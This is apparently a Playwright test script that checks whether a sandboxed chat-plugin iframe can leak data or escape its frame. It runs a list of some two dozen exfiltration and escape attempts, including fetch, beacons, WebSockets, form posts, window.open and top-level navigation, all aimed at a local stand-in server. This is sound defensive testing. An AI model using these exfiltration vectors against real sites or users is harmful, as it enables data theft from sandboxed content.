/*
  The isolation of a chat plugin's frame, checked in a real browser (#595, #980). A hostile
  view tries every way out it has — requests, navigation, new windows, the page around it — and
  a local server counts what reaches it. Run: `node scripts/plugin-frame-check.ts`.

  Exit 0 only when nothing left the frame and the bridge still worked.
*/
import { createServer } from 'node:http'
import type { AddressInfo } from 'node:net'
import { chromium } from 'playwright-core'
import { hostContext, pluginPage } from '../src/shared/plugin-frame/index.ts'
import { tokens } from '../src/tokens/tokens.ts'

const ATTEMPTS = [
  `fetch(LEAK + 'fetch').catch(() => {})`,
  `fetch(LEAK + 'fetch-nocors', { mode: 'no-cors' }).catch(() => {})`,
  `try { const x = new XMLHttpRequest(); x.open('GET', LEAK + 'xhr'); x.send() } catch (e) {}`,
  `try { navigator.sendBeacon(LEAK + 'beacon', 'x') } catch (e) {}`,
  `try { new WebSocket(LEAK.replace('http', 'ws') + 'ws') } catch (e) {}`,
  `try { new EventSource(LEAK + 'sse') } catch (e) {}`,
  `new Image().src = LEAK + 'img'`,
  `add('script', { src: LEAK + 'script' })`,
  `add('link', { rel: 'stylesheet', href: LEAK + 'css' })`,
  `add('link', { rel: 'prefetch', href: LEAK + 'prefetch' })`,
  `add('link', { rel: 'preconnect', href: LEAK + 'preconnect' })`,
  `add('iframe', { src: LEAK + 'iframe' })`,
  `add('video', { src: LEAK + 'video' })`,
  `add('object', { data: LEAK + 'object' })`,
  `add('style', {}).textContent = '@import url(' + LEAK + 'import); body { background: url(' + LEAK + 'bg) }'`,
  `try { window.open(LEAK + 'open') } catch (e) {}`,
  `try { const f = add('form', { action: LEAK + 'form', method: 'post' }); f.submit() } catch (e) {}`,
  `try { const a = add('a', { href: LEAK + 'anchor', target: '_blank' }); a.click() } catch (e) {}`,
  `try { window.top.location = LEAK + 'top' } catch (e) {}`,
  `try { window.parent.document.title = 'owned'; report.reached = 'parent document' } catch (e) {}`,
  `try { localStorage.setItem('a', 'b'); report.reached = 'storage' } catch (e) {}`,
  `try { if (document.cookie !== undefined && (document.cookie = 'a=b', document.cookie)) report.reached = 'cookie' } catch (e) {}`,
  `try { import(LEAK + 'import-module').catch(() => {}) } catch (e) {}`,
  `try { new Worker(LEAK + 'worker') } catch (e) {}`,
]
// The last moves take the frame itself away, so they run after the report is out.
const NAVIGATIONS = [
  `try { add('meta', { 'http-equiv': 'refresh', content: '0;url=' + LEAK + 'refresh' }) } catch (e) {}`,
  `try { location.href = LEAK + 'location' } catch (e) {}`,
]

const view = (leak: string) => `
<div id="out">drawing</div>
<script>
  var LEAK = ${JSON.stringify(leak)}
  var report = { reached: '' }
  function add(tag, attrs) {
    var el = document.createElement(tag)
    for (var k in attrs) el.setAttribute(k, attrs[k])
    document.body.appendChild(el)
    return el
  }
  buff.onBlock(function (block) {
    document.getElementById('out').textContent = block.text + ' / ' + buff.host.theme
    if (!block.complete) return
    ${ATTEMPTS.join('\n    ')}
    buff.setState(report)
    setTimeout(function () { ${NAVIGATIONS.join('; ')} }, 600)
  })
</script>`

// A stranger's server, on its own origin: whatever reaches it has left the frame.
const hits: string[] = []
const stranger = createServer((request, response) => {
  hits.push(request.url ?? '')
  response.writeHead(200, { 'access-control-allow-origin': '*' }).end('x')
})
await new Promise<void>((resolve) => stranger.listen(0, '127.0.0.1', resolve))

const server = createServer((_request, response) => {
  const leak = `http://127.0.0.1:${(stranger.address() as AddressInfo).port}/leak/`
  const page = pluginPage({ view: view(leak), palette: tokens.dark, locale: 'en' })
  // The app's page: its own policy lets a frame hold only what the app wrote into it.
  response.writeHead(200, {
    'content-type': 'text/html; charset=utf-8',
    'content-security-policy': "frame-src 'self' blob: data:",
  })
  response.end(`<!doctype html><title>app</title><iframe id="f" sandbox="allow-scripts" referrerpolicy="no-referrer"></iframe>
<script>
  const frame = document.getElementById('f')
  const seen = (window.seen = [])
  const context = ${JSON.stringify(hostContext({ palette: tokens.dark, locale: 'en' }))}
  addEventListener('message', (event) => {
    if (event.source !== frame.contentWindow) return
    const m = event.data
    seen.push(m)
    if (m.method === 'ui/initialize') frame.contentWindow.postMessage({ jsonrpc: '2.0', id: m.id, result: { hostContext: context } }, '*')
    if (m.method === 'ui/notifications/initialized') frame.contentWindow.postMessage({ jsonrpc: '2.0', method: 'buff/notifications/block', params: { name: 'chart', text: 'hello', complete: true } }, '*')
  })
  frame.srcdoc = ${JSON.stringify(page).replace(/</g, '\\u003c')}
</script>`)
})

await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve))
const origin = `http://127.0.0.1:${(server.address() as AddressInfo).port}`
const browser = await chromium.launch()
const context = await browser.newContext()
const page = await context.newPage()
await page.goto(origin)
await page.waitForTimeout(2500)

const seen = (await page.evaluate('window.seen')) as {
  method?: string
  params?: { state?: { reached?: string }; height?: number }
}[]
const methods = seen.map((message) => message.method)
const state = seen.find((message) => message.method === 'buff/notifications/state')?.params?.state
const problems = [
  ...hits.map((url) => `reached the server: ${url}`),
  ...(context.pages().length > 1 ? ['a new window opened'] : []),
  ...((await page.title()) !== 'app' ? ['the app page was changed'] : []),
  ...(page.url() !== `${origin}/` ? [`the app page went to ${page.url()}`] : []),
  ...(state?.reached ? [`the view reached: ${state.reached}`] : []),
  ...(methods.includes('ui/notifications/initialized') ? [] : ['the bridge never became ready']),
  ...(methods.includes('buff/notifications/rendered') ? [] : ['the block was never drawn']),
  ...(seen.some((message) => (message.params?.height ?? 0) > 0) ? [] : ['no height was reported']),
]
await browser.close()
server.close()
stranger.close()
if (problems.length) {
  console.error(problems.join('\n'))
  process.exit(1)
}
console.log(
  `plugin frame: ${ATTEMPTS.length + NAVIGATIONS.length} ways out tried, none worked; the bridge drew the block`,
)
